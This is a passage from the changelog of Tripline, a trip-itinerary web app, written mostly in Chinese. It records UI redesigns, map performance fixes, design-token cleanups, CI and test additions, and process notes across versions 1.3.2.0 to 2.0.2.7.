- **OpenSpec SDD proper flow**：`openspec/changes/pr12-timeline-utils/` propose → apply（TDD F001-F005 紅→綠）→ archive。補償 PR #213 跳過 pipeline 鐵律（/simplify / /tp-code-verify / /review / /cso --diff 全跑）。
- **/simplify 3-agent parallel** 發現：Timeline.tsx 的 parseStart/EndMinutes 原本漏抽（F005 補齊）、ParsedTime interface 改 internal（YAGNI）。
- **/review** 抓到 NaN 顯示 bug（本次 ship 重點 fix）。
- **Tests**：577 → **595 tests**（+18）。

## [2.0.2.7] - 2026-04-22

Design-review 發現桌機 vs 手機行程一覽用完全不同的 component 渲染（違反「同 DOM tree、CSS 分流 layout」原則），改成統一使用 `TimelineRail`。使用者體感：桌機版時間軸跟手機一樣簡潔 editorial，不再是 4-col stop card。

### Changed
- **`Timeline.tsx` 刪除 `useMediaQuery('(max-width: 760px)')` 分支**：原本 mobile 用 `TimelineRail`、desktop 用 `TimelineEvent` (4-col stop card) 兩個完全不同的 344 行 component。桌機左欄在 PR 3 (v2.0.2.0) 後已 `clamp(375px, 30vw, 400px)` 跟 mobile 同寬，TimelineRail 即為此寬度設計的 editorial compact rail，直接統一即可。
- **`TimelineEvent.tsx` 保留**：僅 `TimelineEntryData` / `TravelData` type export 仍被 `TimelineRail` / `TodayRouteSheet` / `mapDay.ts` 使用。component 本身變成 orphan export（無 JSX 呼叫處），可未來另一個 PR 清理。

### Fixed
- **Desktop/mobile timeline 結構不一致**：同一個 day section 在 desktop 1440 跟 mobile 375 會 render 出不同 DOM tree。現在統一。

## [2.0.2.6] - 2026-04-21

stale PR #179 抽出的 2 個實質 fix，rebased 到 latest master 後重發。API error logging 更詳細、tripExport 從 N+1 改 batch。

### Fixed
- **`tripExport` N+1 → batch days endpoint**：`src/lib/tripExport.ts` 原本迴圈逐天呼叫 API，改 batch 一次拿齊所有 days，export 大行程（10+ 天）時 API round-trip 從 O(N) 降到 O(1)。
- **`api_logs` 記錄 error detail**：`functions/api/_middleware.ts` 原本 error 進 api_logs 只記 code，加 error.message 細節幫助 debug production issue。
- **`trip-pois` PATCH 驗證訊息**：`functions/api/trips/[id]/trip-pois/[tpid].ts` 改善驗證錯誤訊息（具體欄位而非泛用 "invalid input"）。

### Process
- stale PR #179 (2026-04-14) 原 branch 落後 master 180 檔，直接 rebase 不實際。改 cherry-pick 2 個實質 commit 到 fresh branch（`fix/pr10-extracted-from-179`），無 merge conflict。同 cycle 一起 close #192 / #196 / #150 三個完全過時的 PR。

## [2.0.2.5] - 2026-04-21

Lighthouse CI perf baseline infrastructure。autoplan retro 發現沒 baseline 就沒 regression detection，本 PR 建 non-blocking baseline。對使用者無直接變化，但 master push 後 GitHub Actions 會跑 Lighthouse 3 runs × 3 URLs，PR 反而能看到 perf trend。

### Added
- **`lighthouserc.json`** — 3 URL (`/` + TripPage + StopDetailPage) × 3 runs，desktop preset
- **Perf budget (warn-only)**：LCP < 2.5s、TBT < 300ms、CLS < 0.1、perf score ≥ 0.8
- **`.github/workflows/lighthouse.yml`** — push master + workflow_dispatch 觸發、`treosh/lighthouse-ci-action@v12` + artifact upload
- **`docs/lighthouse-ci.md`** — 使用說明 + 如何看 artifact + future roadmap
- **TODOS.md** — 2 週 baseline 穩定後升 P1（warn → error gate）

### Tests
- 539 → **552** (+13): `lighthouse-config.test.ts` + `lighthouse-workflow.test.ts`

## [2.0.2.4] - 2026-04-21

OG link preview MVP。行程連結在 LINE / iMessage / Slack / Twitter 分享時終於有預覽（藍底 + Tripline 品牌 + 副標），不再是白板。autoplan CEO retro 發現的「Tripline 唯一 distribution channel 完全沒開發」的問題。

### Added
- **Static brand OG image** (`public/og/tripline-default.png`)：1200×630 PNG，Tripline Ocean 藍底 + 白字大標「Tripline」+ 副標「和旅伴一起查看精美行程」+ 裝飾 dot pattern。用 `scripts/generate-og-image.mjs` (sharp + inline SVG) 在 build 時或手動產生。
- **`index.html` OG + Twitter card meta**：完整 `og:type / site_name / title / description / image / image:width / image:height / url` + `twitter:card=summary_large_image / title / description / image`。
- **`_headers` `/og/*` Cache-Control**：`public, max-age=86400` + `X-Content-Type-Options: nosniff`，OG image 24h CDN cache。
- **`TODOS.md` dynamic OG roadmap**：Per-trip 動態 OG image (行程名 + 天數 + 目的地) 的 future scope + blockers (Cloudflare Workers 上 @vercel/og 相容性 + 中文字型載入 + KV cache)。

### Tests
- `og-image.test.ts` (PNG 存在 + size guard)、`og-meta.test.ts` (8 og: props + twitter card)、`og-headers.test.ts` (_headers rule)
- 522 → **539** (+17) 測試總數

## [2.0.2.3] - 2026-04-21

autoplan retrospective 發現的 11 項修復：4 個 regression/假對齊 + 7 個 quality/perf。重要體感：
- 桌機切深色模式後地圖也跟著切（原本永遠淺色）
- 切行程後地圖 focus 跟著切（原本停在上一個行程視角）
- 每天的 polyline 顏色 + 虛實交替，色盲族群也能分辨
- Mobile 底部 tab「訊息」改「助理」（使用者不再以為是 LINE 訊息）
- 左欄 scroll 到哪天，右側地圖自動平移到那天路線

### Fixed
- **TripMapRail `dark` prop 缺失** (F001)：TripPage 沒傳 `dark={isDark}`，dark mode 下地圖底圖永遠淺色。補上 + `useLeafletMap` 收到 `dark` 觸發 tile swap。
- **`fitDoneRef` 跨行程不 reset** (F002)：切行程時 TripMapRail 不重掛，`fitBounds` 不再跑，地圖停在上一個行程焦點。加 `key={trip.id}` 強制 remount。
- **Mobile Hero title 假對齊** (F003)：DESIGN.md 宣稱 mobile hero title 24px 但 CSS 只有 22px。補 `@media (max-width: 760px)` override 對齊 DESIGN.md type scale。
- **`color-scheme` 宣告缺失** (F004)：`html` 加 `color-scheme: light dark`，瀏覽器原生 scrollbar / select / date input 在 dark mode 正確轉暗（之前是白色破相）。

### Changed
- **TripMapRail 改 `React.lazy()`** (F005)：150KB Leaflet chunk 不再從 TripPage 初始 load，mobile 使用者 TTI 受益。desktop ≥1024 才 import。
- **Day Polyline dashArray 色盲友善** (F008)：`src/lib/dayPalette.ts` 新增 `dayPolylineStyle(dayNum)` helper，奇數天 solid、偶數天 `dashArray: '6,4'`。10 色 palette + 虛實交替，sky/cyan 跟 rose/fuchsia 對色盲族群也可分辨。
- **MobileBottomNav「訊息」→「助理」** (F009)：tab label 修正語意誤導（使用者原以為是 message inbox），aria-label 同步。
- **`看地圖` chip tap target 44px** (F010)：`min-height: 44px` + `display: inline-flex; align-items: center;`，符合 Apple HIG 最小觸控目標。

### Added
- **TripMapRail scroll fly-to active day** (F007)：IntersectionObserver 監測 timeline 每天 section 進入 viewport，地圖 `panTo(dayCenter)` 跟著。靜態地圖變成 spatial context。
- **TripMapRail marker click integration test** (F006)：原本 `map: null` mock 讓核心 Leaflet click 邏輯零覆蓋，改用 fake marker 模擬 click → assert navigate 被 called。
- **MapPage `?day=N` runtime test** (F011)：原本 string-match test 升級為 mount + assert：`?day=2` → initialDayNum=2、`?day=abc` → fallback day 1、`?day=999` → fallback day 1。

### Process
- **OpenSpec proper SDD flow**：`openspec/changes/pr6-autoplan-findings/` 先 propose 後 apply（merge 後 archive）。對齊 CLAUDE.md「禁止跳過 propose」。

### Tests
- 501 → **522** (+21) 測試總數

## [2.0.2.2] - 2026-04-21

Design review v2 follow-up cleanup。清除 6 項 low tech debt + editorial logo 一致性 + QA 測試邏輯修正。這次走完整 OpenSpec `propose → apply → archive` 流程（補 PR 1-4 跳過的 SDD 規範）。使用者體感：StopDetailPage 點 logo 也可以回首頁了（跟其他頁一致）。其餘是 inline-refactor 無視覺變動。

### Changed
- **StopDetailPage header 改用 `<TriplineLogo>` component**：原本是 inline `Trip/Line` wordmark，editorial「logo → home」慣例 PR 1 只修到 PageNav 內的 logo，現在 StopDetailPage 也對齊（點 logo `navigate('/')`）。
- **`DaySection` 2 處 inline `style={{}}` 搬到 CSS class**（`.ocean-hero-chips` / `.ocean-hero-chips-left`）：避免 React re-render 產生新 object ref (RBP-22)。警告 banner 的 `style` 因含 `var(--color-warning)` 動態值保留。
- **`TripMapRail` scoped style 改 singleton injection**：原本 inline `<style>` 每 render 產生新 node，改 `document.head.querySelector` guard + 一次 inject。`<TripMapRail>` 多實例共用同一 style node。
- **`OverflowMenu.needsDivider` 邏輯簡化**：移除 `|| prev.action !== item.action` 分支（PR 3 後 group structure 已充分表達 divider 語義）。divider 位置不變，由 structural test 守住。

### Removed
- **`src/components/trip/InfoPanel.tsx`**：PR 3 後 sidebar 已刪，InfoPanel orphan（無任何 `import InfoPanel` 存在），本 PR 完整移除。
- **`css/tokens.css` dead classes**：`.ocean-body` / `.ocean-main` / `.ocean-side` / `.info-panel` 及對應 `@media print` fallback、`--info-panel-w` CSS variable。
- **`src/pages/TripPage.tsx` SCOPED_STYLES dead rule**：`.print-mode .info-panel { display: none !important; }` InfoPanel 刪後已無用（/review HIGH finding）。

### Fixed
- **`.playwright-mcp/qa-pr3.mjs` T8 sticky 邏輯**：原本 assert 「scroll 前後 top 相同」誤判（sticky 設計就是要改變）。改 3-step scroll：initial → scroll 400（sticky 啟動 top≈nav-h 48）→ scroll 800（保持 top≈48 不變）。T8 現 pass。

### Added
- **`tests/unit/dead-css-cleanup.test.ts`**：守住 tokens.css 跟 TripPage SCOPED_STYLES 不再含 `.info-panel` 等 dead rules。
- **`tests/unit/stop-detail-topbar-layout.test.tsx`**：375px narrow viewport structural assertion（back-btn + crumb + TriplineLogo 三欄 flex layout 不 overflow）。
- **`openspec/changes/archive/2026-04-21-pr5-cleanup-follow-up/`**：完整 propose + apply + archive 流程文件（proposal / tasks × 7 F / design / plan / progress.jsonl）。這是 design-review-v2 cycle 後首次嚴格走 OpenSpec SDD 的 PR。

### Tests
測試總數：469 → **501**（+32）。新增覆蓋：
- `F001-F007` 每個 feature 的 red test（dead-css、onClearSheet optional、inline style removed、singleton injection、needsDivider grouping、StopDetailPage TriplineLogo、TripPage SCOPED_STYLES、stop-detail-topbar-layout）
- F007 QA script T8 修正後 verify pass

### 意義
本 PR 除了清 tech debt，更重要的是：這是 `design-review-v2` 系列 4 個 feature PR 後**首次嚴格走 OpenSpec SDD 流程**（PR 1-4 都跳了 propose → PR 4 retrofit 補寫、PR 5 pre-implementation 寫）。之後 PR 全部須先 propose 再實作，禁止再跳過。

## [2.0.2.1] - 2026-04-21

OpenSpec retrofit + 文件同步。Design review v2 的 3 個 PR（v2.0.1.1 / v2.0.1.2 / v2.0.2.0）未走 OpenSpec `propose` 流程，違反 CLAUDE.md 規範。本次事後補齊完整 spec trail，並把 CLAUDE.md 過時描述同步到 v2.0.2.0 實際狀態。對使用者無功能變更。

### Docs
- **`openspec/changes/archive/2026-04-21-design-review-v2-retrofit/`** — 完整 retrofit change archive：proposal / tasks (27 item × 3 phase) / design (14 題 Q&A 決策) / plan / progress.jsonl
- **`openspec/specs/mobile-bottom-nav.md`** — 4-tab route-based IA 規格
- **`openspec/specs/trip-map-rail.md`** — sticky desktop map rail 規格（≥1024px 斷點、clamp 左欄、Leaflet NaN guard）
- **`openspec/specs/day-palette.md`** — 10 色 Tailwind -500 qualitative palette（DESIGN.md Data Visualization 例外的落地規格）

### Changed
- **CLAUDE.md**：`ManagePage` 標注 AI 編輯聊天（非「行程列表」）、加入 `TripMapRail` component、新增 Desktop 2-col layout 段落、新增 MobileBottomNav 4-tab 段落、開發規則加「未走 OpenSpec propose 須補 retroactive archive」條文

## [2.0.2.0] - 2026-04-21

IA 重構 + desktop map rail。Design review v2 的最後一波，把行動 nav 從 5 tab 雜訊收斂到 4 個 route、desktop 從 sidebar 塞小卡改成 sticky 大地圖。使用者體感：
- 桌機打開行程頁，右邊常駐一張全行程地圖，scroll 時跟著，點 pin 直接進 stop 詳情
- 手機底部 tab 只剩 4 個且每個都通到一個 route（不再是混 scroll / 開 sheet / 跳頁的雜燴）
- 每天的 hero 有「看地圖」chip，一鍵看當天全部 stops 在地圖上的分布
- 每天的路線在地圖上用不同顏色（10 色輪流），一眼分得出今天路徑跟明天路徑

### Added
- **`TripMapRail` 新 component**：桌機 ≥1024px 右欄 sticky Leaflet 地圖。全行程 pins + 每天不同色 polyline，點 pin 直接 `navigate('/trip/:id/stop/:entryId')`。地圖高度 `calc(100dvh - nav-h)`，左欄 scroll 時地圖固定。
- **Day color palette (`src/lib/dayPalette.ts`)**：Tailwind 10 色 `-500` (sky/teal/amber/rose/violet/lime/orange/cyan/fuchsia/emerald)，day 1-10 輪流；超過 10 天 modulo wrap；0/負數/NaN/Infinity 都 fallback 到 day 1 色（`dayColor()` 有完整 guard）。對應 DESIGN.md 的 Data Visualization 例外。
- **Day Hero「🗺 看地圖」chip**：每天 eyebrow 右側 Ocean 色 link，導到 `/trip/:id/map?day=N`，MapPage 讀 query param `fitBounds` 到當天 pins。
- **`MobileBottomNav` 的 `看地圖` chip icon**：Icon.tsx 補 `map` SVG（line-stroke 1.75px pinpoint + 方格）。
- **`useMediaQuery` hook (`src/hooks/useMediaQuery.ts`)**：SSR safe，同步讀 `window.matchMedia`。
- **11 個 new unit tests**：`dayPalette`（10 色 + guard）、`mobile-bottom-nav-route`（active 判斷不誤觸 `/manage/map-xxx`）、`trip-map-rail-visibility`、`trip-map-rail-focus`、`day-section-map-link`、`map-page-day-query`、`no-inline-day-map`、`useLeafletMap` NaN zoom guard。測試總數：424 → **469**。

### Changed
- **`MobileBottomNav` 5 tab → 4 tab route-based**：
  - 行程 → `navigate('/trip/:id')` + scroll-to-top
  - 地圖 → `navigate('/trip/:id/map')` ← 新
  - 訊息 → `navigate('/manage')`（原本叫「編輯」）
  - 更多 → 開 `action-menu` sheet
  - Active 狀態改讀 `useLocation().pathname` + regex `/\/trip\/[^/]+\/map/` 嚴格比對。
  - CSS `grid-template-columns: repeat(5, 1fr)` → `repeat(4, 1fr)`。
- **Desktop 2-col layout**：
  - `<1024px`：單欄（mobile-first）+ bottom nav 地圖 tab 看地圖
  - `≥1024px`：`grid-template-columns: clamp(375px, 30vw, 400px) 1fr` 左行程右 map rail
  - 斷點依據：iPad Pro 13" portrait (1024px) 才啟用雙欄；11" 以下 portrait 維持單欄（map rail 擠，直接 map tab 全畫面體驗更好）。
- **`DaySection` 拿掉 inline `<OceanMap mode="overview">`**：每天不再內嵌一張小地圖。全行程地圖由桌機右欄 map rail + 行動端 `/trip/:id/map` tab 承擔。
- **Desktop `OverflowMenu` 補 3 個 sheet 入口**：今日路線 / AI 建議 / 航班（PR 1 砍 topbar dead tab 後 desktop 失去這三個入口的 tech debt 在這補齊）。
- **`TripPage.tsx` 清理**：topbar 中央 tab bar shell 整個拿掉（PR 1 砍 button，PR 3 拿 container）；body render 不再依賴 `activeTripId` selector race，直接用 `trip.id`。

### Fixed
- **`useLeafletMap.fitBounds` single-pin NaN zoom**：map 尚未完全 init 時 `getZoom()` 可能回 NaN，`Math.max(NaN, 14)` 會讓 setView 變 NaN 靜默失敗。加 `Number.isFinite(z)` guard。

### Design System
- **Desktop sidebar 刪除**（progress / 今日行程 / 住宿 3 張小卡）：editorial direction 認這些是 chrome 而非核心內容，main timeline 跟 map rail 已充分覆蓋。配合 user 選項 Q1=A。
- **IA 從混血（tab bar + action bar）回歸純 tab bar**：4 tab 全部是 route-based section 切換，每個 tab 是獨立 view，對齊 iOS HIG 原則。
- **10 色 day palette 是 DESIGN.md Color section Data Visualization 例外的第一個落地**：UI chrome 仍嚴守 Ocean 單 accent。

## [2.0.1.2] - 2026-04-21

設計系統對齊：mobile 字體不再用 em 繼承縮小、三種 glass blur 收斂成一個、警語改 warning 色、AI 編輯 pill 回歸 Ocean 單一 accent。使用者體感：手機讀行程字變整齊、注意事項不再像錯誤訊息、整體視覺語彙一致。

### Added
- **Mobile Type Scale (DESIGN.md)**：新增 `## Type Scale (Mobile ≤760px)` 完整表格，body 在 mobile 下降到 16px、callout 15px、subheadline 14px，其他維持 desktop 尺寸。760px 斷點刻意設在 iPad mini portrait (744px) 以下 + iPad 10/11 portrait (810/820px) 以下，所有 tablet ≥768px 維持 desktop scale。
- **Data Visualization 例外**（DESIGN.md Color section）：明文允許地圖 polyline、chart series 用 10 色 qualitative palette（Tailwind `{sky,teal,amber,rose,violet,lime,orange,cyan,fuchsia,emerald}-500`），UI chrome 仍嚴守 Ocean 單 accent。為 PR 3 的 day palette 先鋪路。
- **Token `--font-size-eyebrow: 0.625rem` (10px)**：補齊 DAY 01 / STOPS 等大寫 section header 專用字級。`caption2 (11px)` 保留給 NIGHT 1 等最小 meta label。
- **Token `--blur-glass: 14px`**：所有 glass 材質（topbar / bottom-nav / sheet）統一使用。

### Changed
- **Glass 統一 14px**：`.ocean-topbar`、`.ocean-bottom-nav`、`InfoSheet` 全部 `backdrop-filter: blur(var(--blur-glass))`。原本 12 / 14 / 28 三種 blur 強度收斂到一個。
- **Sheet 拿掉 `saturate(1.8)`**：對齊 editorial clean direction，sheet 不再做 HDR-like 飽和度拉升。配合 bg opacity 88%→94% 維持邊緣可見度。
- **AI 編輯 pill 改 Ocean fill**：從黑底 + cyan dot 改成 Ocean accent 填色 + 白字。補齊 hover (`brightness(0.92)`) / focus-visible (白色 ring) / active (`brightness(0.85)`) 三個 state。單一 Ocean accent 原則回歸。
- **注意事項卡 destructive → warning amber**：`#C13515` 紅 → `#F48C06` 橘黃。警語不再跟錯誤訊息同色，semantic 準確。
- **Stop card title 確認 17px (headline)**：DESIGN.md 定義 stop name = headline 17px，PR 1 已對齊，本 PR 加測試守住。
- **Hardcode 10/11px 全面 token 化**：tokens.css、DayNav、InfoBox、Shop、Restaurant、ManagePage、MapPage、StopDetailPage 所有 font-size 10px/11px 改用 `var(--font-size-eyebrow)` / `var(--font-size-caption2)`。
- **DESIGN.md `caption2` 與 `eyebrow` 命名分離**：明文寫清楚用途不同，避免未來誤用。

### Fixed
- **`.ocean-bottom-nav-btn` tap target**：padding 10px → 13px + `min-height: 44px` 防呆，符合 Apple HIG 44×44 觸控目標最小值。
- **`.color-mode-preview .cmp-input`**：`border-radius: 4px` hardcode → `var(--radius-xs)` token，消除設計系統破口。
- **`[data-tl-card]` 拿掉 `blur(6px)`**：DESIGN.md 明確寫「不再給 timeline card 用 glass」，實作對齊。

### Tests
- 新增 36 個單元測試（pr2-tokens、pr2-mobile-scale、design-md-sections）：
  - DESIGN.md 要有 Mobile Type Scale section + DV 例外條文
  - tokens.css 要有 `--font-size-eyebrow` + `--blur-glass` 宣告
  - CSS 不得再出現 `blur(12px)` / `blur(28px)` / `saturate(1.8)`
  - `.ocean-bottom-nav-btn` padding + min-height 守住 tap target
  - AI pill `:hover` / `:focus-visible` / `:active` state 存在
- 測試總數：388 → **424**。

## [2.0.1.1] - 2026-04-21

Design review 後的 Tier 0 bug fix：補缺 icon、清死連結、修字體破洞、修 user-trap。使用者體感：底部 5 個 tab 每個都有 icon、topbar 不再有點了沒反應的按鈕、權限管理頁點 logo 可回首頁。

### Fixed
- **MobileBottomNav「編輯」「更多」終於有 icon**：原本這兩個 tab 只有文字（10px 極小），另外三個（行程/建議/航班）有 icon。現在整排一致。
- **Topbar 三個死連結拿掉**：「路線 / 航班 / AI 建議」點下去沒反應（router 沒掛對應路由），整個拿掉避免誤導。原本開啟的 sheet 仍可從底部 bar 觸發。
- **AdminPage 不再 dead-end**：`/admin` 原本右上有 × 關閉但那是獨立頁不是 modal，按瀏覽器返回可能跳外站。改：`TriplineLogo` 包 `<Link to="/">`，點 logo 可回首頁（所有頁面通用）；AdminPage 右上 × 移除，避免 modal/page 混淆。
- **非整數字體破洞**：DayNav eyebrow 9.5px、day-chip area 11.5px、hero eyebrow 10.5px、InfoBox heading 10.5px、Manage hero eyebrow 10.5px 改為整數 10/11px 對齊 DESIGN.md type scale。原本因 `em` 繼承失控產生的 subpixel render 不一致消失。

### Changed
- **`TriplineLogo` 統一變成 `<Link to="/">`**：所有頁面（ManagePage / AdminPage / TripPage / MapPage / StopDetailPage）左上 logo 都可點回首頁。對齊 Airbnb / NYTimes 等 editorial 網站慣例。
- **`PageNav.onClose` 改 optional**：modal-like 頁面傳 `onClose` 才會 render × 按鈕，standalone page 省略即可避免語意混淆。
- **`Icon.tsx`**：補 `edit`（鉛筆）與 `menu`（三橫線）SVG；刪除重複且未使用的 `pencil` entry。

### Added
- **18 個新單元測試**：`tripline-logo-link`（link 導向 `/`）、`icon-edit-menu`（edit/menu SVG 非空）、`mobile-bottom-nav-entries`（5 個 tab 全 render）、`no-fractional-fontsize`（CSS 非整數 px guard）、`trip-page-sheet-default`（RTL mount 驗 sheet 預設關）、`admin-page`（TriplineLogo link 可達）。測試總數 370 → 388。

### Dev infra
- **`vite.config.ts` 加 `optimizeDeps.include: ['leaflet']`**：解決 pull 後 dev server 無法 resolve `leaflet` 卡住 OceanMap 的問題。leaflet 是 CJS/ESM 混用包，vite 8 的 on-demand 自動 prebundle 觸發 race；`supercluster` 是純 ESM 不需手動 include。

### Known limitations（留 PR 3）
- **Desktop 失去 `today-route` / `suggestions` / `flights` 3 sheet 入口**：目前只有 MobileBottomNav 能開啟（mobile 仍正常）。PR 3 IA 重構會改成 4-tab route (`行程 / 地圖 / 訊息 / 更多`)，完整補 desktop 入口。
- **font-size 目前仍 hardcode px**：對齊 DESIGN.md type scale 但還沒全部用 CSS token。PR 2 Typography pass 會補 `--font-size-eyebrow` 等 token，`tokens.css:304` 的 `border-radius: 4px` pre-existing 未用 `var(--radius-xs)` 也一併處理。
- **`.ocean-bottom-nav-btn` padding 41px < 44px Apple HIG**：pre-existing，PR 2/3 會一起修到 ≥44px。

## [2.0.1.0] - 2026-04-20

Ocean v2 發布後的 `/simplify` code health 循環：消除重複、收斂 helper、優化地圖效能、補足單元測試。使用者體感：地圖切換景點反應更快、無視覺變化。

### Changed
- **OceanMap marker cache 重構**：拆成 create effect（pins 變動時建 marker）+ diff 式 update effect（focus 變動時只 `setIcon` 受影響的 2~5 個 marker）。原本每次 focus 切換全量重建整層 `L.LayerGroup`，10 pins × 5 次切換 = 50 次 marker 重建；現在只剩 ~10 次 setIcon。
- **OceanMap cluster path 拆 create/update**：Supercluster index 建一次，focus 變動用 `clusterRefreshRef` 觸發 `refresh()`，不再重建 index。TripPage overview >10 pins 的 cluster 模式大量級也受益。
- **Segment polyline 改 `setStyle`**：`isActive` 切換不再 `remove()` + `L.polyline()` 重畫，直接改屬性。
- **`pinIndexById` Map 取代 `pins.findIndex`**：marker 迴圈內每個 pin 都查 O(N) → 一次性建 Map 後 O(1) 查。

### Added
- **`BreadcrumbCrumbs` 共用組件**：StopDetailPage/MapPage 的 crumb 分段渲染抽出來，用 `classPrefix` 支援各頁 scoped style。
- **`mapDay.ts` 三個共用 helper**：`findEntryInDays`（跨日查 entry）、`parseLocalDate`（YYYY-MM-DD 嚴格解析，拒絕 `2026-02-30` rollover）、`formatDateLabel`（M/D 無補零）。StopDetailPage、MapPage、DayNav 三處重複定義收斂。
- **21 個新單元測試**：涵蓋三個新 helper 全部分支（null / invalid / happy / 邊界）、`BreadcrumbCrumbs` 6 項行為、`formatPillLabel` fallback 路徑。測試總數 340 → 364。

### Fixed
- **focus state 同步修正**：OceanMap update effect 的 deps 加 `map` / `onMarkerClick`，避免 create 重建後 focus state 被 reset 成 idle。
- **`parseLocalDate` 拒絕溢位日期**：`2026-02-30` 原本會被 JS Date 靜默解讀為 3/2，現在加 round-trip 檢查正確回傳 null。
- **`markersRef` cleanup 條件式 reset**：Strict Mode 雙 mount 之間避免新 map 被舊 cleanup 清空。
- **`focusStateRef` 移進 useEffect**：原本在 render phase 直接賦值違反 React 純度，concurrent render abort 會讓 ref reflect aborted state。
- **`findEntryInDays` 加 `Number.isFinite` 守衛**：`entryId=NaN` 直接 return null。

### Removed
- **`height: 100% !important` CSS hack**：改用 `fillParent` prop + `[data-fill-parent="true"]` selector。
- **重複的 `findEntryInDays` / `formatDateLabel` 定義**：StopDetailPage、MapPage 兩處拷貝刪除。
- **DayNav 三處 `new Date(date + 'T00:00:00')` 手寫 idiom**：統一用 `parseLocalDate`。

## [2.0.0.0] - 2026-04-20 — Ocean 大改版里程碑

這版宣告 Ocean 重設計（PR1 Leaflet 基建 + PR2 景點詳情頁 + PR3 全圖地圖頁）完整發布。
所有主要頁面視覺語言統一為 Airbnb editorial 風（白底 + hairline + rounded-xl + 單一 Ocean accent）。

### Added
- **全圖地圖頁 `/trip/:id/map` + `/trip/:id/stop/:id/map`**：行程一覽頁與景點明細頁的地圖現在都能切到全螢幕模式。入口是地圖右上的 `⤢` expand icon。
- **Funliday 風互動地圖導覽**：全圖頁由上到下是 breadcrumb topbar + 全螢幕 OceanMap + 日期 tabs（underlined style）+ 橫向 swipe entry cards（snap-scroll）。日期 tab 切換當日、card swipe/click 讓 map flyTo 該景點。IntersectionObserver 偵測中央卡片自動同步 focus。
- **Deep link 支援**：從 StopDetailPage 的 `⤢` 進入會自動切到該景點所屬日期並 focus；從 DaySection map 進入會鎖定那一天；從 trip overview 進入預設 Day 1。

### Changed
- **Padding trick centred swipe cards**：`.map-page-cards padding-inline: max(16px, calc(50% - 110px))` 讓第一張和最後一張 card 都能 snap 到 centre，不會卡左/右邊。

## [1.3.4.0] - 2026-04-20

### Added
- **ManagePage `/manage` 整頁重新設計**：跟景點詳情頁統一視覺語言 — breadcrumb topbar（sticky glass blur + 52px + ← back button + eyebrow「AI 編輯」+ trip selector pill + Trip/Line online logo）+ hero「訊息紀錄」title + subtitle「修改行程內容或向 Tripline 請教建議，處理時間約 30 秒」。chat bubble 去 AI slop（border-l-[3px] border-accent quote 改 hairline box）、mode toggle「修改/提問」改 outline-only pill、input bar 去 shadow-md 改 hairline + focus-within accent。
- **401/403 AuthRequiredCard**：`/manage` 認證失敗從「無法存取，請重新整理頁面」模糊訊息改 editorial card，本機顯示 `.dev.vars` + `DEV_MOCK_EMAIL` 設定步驟 + code snippet，生產顯示「前往 Cloudflare Access 登入」accent button。

### Fixed
- **Markdown parser 處理 legacy DB 資料**：renderMarkdown 兜底 unescape literal `\n`（兩字元）→ 真換行、`\t` → tab、`\|` → |；保留 fenced code blocks 內字元不動。解決 AI 回覆的 `## 標題\n\n內容\n- item` 表格 / 標題 / bullet list 顯示破掉的問題。
- **Icon registry 補 chevron-left / chevron-right**：ManagePage + StopDetailPage 的返回按鈕以前因為 Icon 元件對未知 name 回 null，`<Icon name="chevron-left" />` render 成空 button，使用者看不到 affordance。現已補進 Material Symbols path data。
- **本機 mock auth 文件修正**：CLAUDE.md 原寫「`.env.local` 的 `DEV_MOCK_EMAIL`」實際上 wrangler 只讀 `.dev.vars`。新人 onboard 設錯地方導致 `/manage` 一直 401。`.dev.vars.example` 補 `DEV_MOCK_EMAIL` + `ADMIN_EMAIL` 範例 + 註解、CLAUDE.md 指向正確檔案 + 附 `cp .dev.vars.example .dev.vars` 指令 + 重啟 dev 提示。

## [1.3.3.0] - 2026-04-20

### Changed
- **景點詳情頁重新設計（Airbnb editorial 風）**：StopDetailPage layout 整頁重寫 — breadcrumb topbar 取代重複標題、hero title 放大 26-30px、地圖套 rounded 16px 卡片 + aspect-ratio 16:9 + 雙層 shadow、desktop CTA 改 inline（不再 sticky 蓋住內容）、subtitle/note 字級升到 16px body。Mobile topbar breadcrumb 不再換行，trip title 桌機才顯示。
- **餐廳正備選視覺層級分明**：`Restaurant` 元件改白底 + 1px hairline border + rounded-xl，新增 `variant="hero"` 給正餐廳（accent outline + 淺藍漸層底），`variant="standard"` 給備選。InfoBox `RestaurantsBox` 整片 `bg-accent-bg` 藍底拿掉，改 eyebrow heading（10px uppercase + accent icon），備選改精簡 row（name + category + rating + chevron），展開後 render standard Restaurant 卡片。
- **購物必買 chip 化**：`Shop` 元件必買從「沖繩甜王草莓、山芋片、金枕紅心西瓜」inline 一串文字改成每項獨立 accent pill chip（dashed top border 區隔），category 從 `<strong>xxx：</strong>` 改成 rounded-full chip，白底 + hairline 卡片。
- **DayNav 瘦身 ×2**：chip 從 4 行堆疊（DAY + 日期 + 區名 + 6 dots）改成單行水平排版「DAY 01 · 7/29 Wed · 北谷」，高度 147 → 55px（-63%）。桌機再改 GitHub/Apple HIG underlined tab style（無 border、accent 文字色 + 2px underline active），55 → 37px。總 chrome（topbar + daystrip）13% → 11%。Mobile 維持 pill card style（橫滑 snap-scroll）。
- **InfoBox 家族整體同步**：Hotel 展開的 parking / shopping panels 也獲益於 InfoBox wrapper redesign（去藍底 + eyebrow + hairline）。

## [1.3.2.0] - 2026-04-19

### Added
- **POI 景點詳情頁 `/trip/:tripId/stop/:entryId`**：點任一景點跳新頁，顯示 Ocean 地圖（單點聚焦 280px）+ DAY/日期/時間 eyebrow + 大標 + 備註 + 相關資訊（infoBoxes：餐廳備選/停車/預約等）+ 底部 accent 圓角按鈕「在 Google Maps 開啟導航」。手機/桌機共用同一 layout，桌機 maxWidth 720px 置中。
- **`TripLayout` + `TripContext`**：`/trip/:tripId/*` 子路由共用同一份 trip+days fetch，StopDetailPage 不再重抓。
- **`useScrollRestoreOnBack` hook**：從詳情頁按返回時，TripPage 自動捲回原 entry（`useLayoutEffect` + `requestAnimationFrame` + `[data-scroll-anchor]` 查找），用完 state 自動清空避免重捲。

### Changed
- **Timeline row 整行可點**：手機 `TimelineRail` + 桌機 `TimelineEvent` 整個景點 row 現在都是 tap target（Enter / Space / click 皆觸發），跳到詳情頁。桌機 row `role="button"` + focus-visible outline，hover 時右側 chevron 前推 3px。
- **拿掉 inline expand**：原 TimelineRail 展開段（note / description / locations / infoBoxes）移到 StopDetailPage 承接。精簡 row 視覺，只留 name/time/type/rating/note。

### Migration
- Router 結構從平坦 `<Route path="/trip/:tripId" element={<TripPage />} />` 改為 nested layout：
  ```
  /trip/:tripId        TripLayout
    ├── (index)        TripPage
    └── stop/:entryId  StopDetailPage
  ```
